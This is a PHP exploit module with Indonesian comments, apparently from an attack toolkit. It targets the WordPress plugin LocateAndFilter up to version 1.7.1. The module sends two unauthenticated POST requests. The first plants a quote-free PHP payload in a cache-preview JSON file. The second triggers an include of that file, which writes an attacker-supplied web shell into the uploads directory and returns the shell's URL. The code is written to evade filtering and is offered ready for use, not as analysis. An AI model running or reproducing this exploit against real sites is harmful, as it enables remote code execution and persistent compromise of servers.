<?php
/**
 * bbhx — mod-locateandfilter
 * modul unauth: LocateAndFilter <= 1.7.1 (CVE-2026-116625)
 *
 * Alur (2 POST tanpa cookie/nonce, Linux):
 *   1) POST admin/partials/locate-and-filter-preview.php  (nonce check dikomentari)
 *      + locate-anything-marker-symbol = PHP payload -> ketulis mentah ke
 *        wp-content/uploads/locateandfilter-cache/cache-preview.json (lewat wp_json_encode)
 *   2) POST wp-admin/admin-ajax.php?action=getMarkers&map_id=preview
 *      -> get_local_file_contents() nge-include cache-preview.json -> payload jalan.
 *
 * Payload ditulis tanpa kutip tunggal/ganda/backslash (kena wp_magic_quotes + urldecode +
 * wp_json_encode di jalur preview). Path & isi shell dikirim base64 lewat POST[0]/POST[1].
 *
 * Catatan: preview.php motong path pakai explode('/wp-content/', dirname(__FILE__)) ->
 * di server Windows (dirname pakai backslash) langkah 1 gagal; modul balas null jujur.
 */

/** PHP payload yang ditanam di marker; WAJIB tanpa ' " \ */
function laf_payload() {
    return '<?php while(ob_get_level())ob_end_clean();'
        . 'if(false===file_put_contents(ABSPATH.base64_decode($_POST[0]),base64_decode($_POST[1])))'
        . '{echo chr(91).base64_encode(chr(70).chr(65).chr(73).chr(76)).chr(93);exit;}'
        . 'echo chr(91).base64_encode(chr(76).chr(65).chr(58).chr(79).chr(75)).chr(93);exit;?>';
}

/** penanda sukses yang dicetak payload: "[LA:OK]" (di-base64-kan biar aman dari JSON quote) */
function laf_ok_marker() {
    return '[' . base64_encode('LA:OK') . ']'; // [TEE6T0s=]
}

/** path uploads relatif terhadap ABSPATH, mis. "wp-content/uploads/" */
function laf_uploads_rel(Http $h, $uploadsUrl = '') {
    $basePath = parse_url($h->base, PHP_URL_PATH);
    $basePath = $basePath ? rtrim($basePath, '/') : '';
    $upPath = $uploadsUrl ? parse_url($uploadsUrl, PHP_URL_PATH) : '';
    if ($upPath) {
        if ($basePath !== '' && strpos($upPath, $basePath . '/') === 0) {
            $rel = substr($upPath, strlen($basePath) + 1);
        } else {
            $rel = ltrim($upPath, '/');
        }
        $rel = trim($rel, '/');
        if ($rel !== '') return $rel . '/';
    }
    return 'wp-content/uploads/';
}

/** langkah 1: tanam payload PHP ke cache-preview.json lewat preview partial */
function laf_poison(Http $h, &$detail = null) {
    $url = $h->u('/wp-content/plugins/locateandfilter/admin/partials/locate-and-filter-preview.php');
    $r = $h->request($url, null, [
        'locate-anything-source'               => 'post',
        'locate-anything-googleplaces'         => '1',
        'locate-anything-marker-type'          => 'awesome',
        'locate-anything-usergeolocation-zoom' => '1',
        'locate-anything-marker-color'         => 'red',
        'locate-anything-marker-symbol-color'  => 'white',
        'locate-anything-marker-symbol'        => laf_payload(),
    ]);
    $detail = 'code ' . $r['code'] . ' len ' . strlen((string) $r['body']);
    return $r['code'] === 200;
}

/** langkah 2: trigger include cache + tulis $content ke ABSPATH.$relPath (base64) */
function laf_trigger(Http $h, $relPath, $content, &$detail = null) {
    $url = $h->u('/wp-admin/admin-ajax.php?action=getMarkers');
    $r = $h->request($url, null, [
        'map_id' => 'preview',
        '0'      => base64_encode($relPath),
        '1'      => base64_encode($content),
    ]);
    $ok = has($r['body'], laf_ok_marker());
    $detail = 'code ' . $r['code'] . ' body ' . substr(trim(strip_tags((string) $r['body'])), 0, 120);
    return $ok;
}

/**
 * CVE-2026-116625: poison cache-preview.json lalu trigger include -> tulis shell ke uploads.
 * Return URL shell (belum diverifikasi; pemanggil yg verify_shell) atau null.
 */
function try_locateandfilter(Http $h, $shellName, $uploadsUrl = '', $knownPatched = false, $version = null) {
    if ($knownPatched) {
        dbg('locateandfilter: versi ' . ($version ?: '?') . ' sudah ditambal (butuh <= 1.7.1) -> skip');
        return null;
    }
    $d1 = '';
    if (!laf_poison($h, $d1)) {
        dbg('locateandfilter: poison gagal (' . $d1 . ')');
        return null;
    }
    $rel = laf_uploads_rel($h, $uploadsUrl) . $shellName;
    $d2 = '';
    if (!laf_trigger($h, $rel, shell_code(), $d2)) {
        dbg('locateandfilter: trigger gagal (' . $d2 . ')');
        return null;
    }
    return $h->u('/' . ltrim($rel, '/'));
}
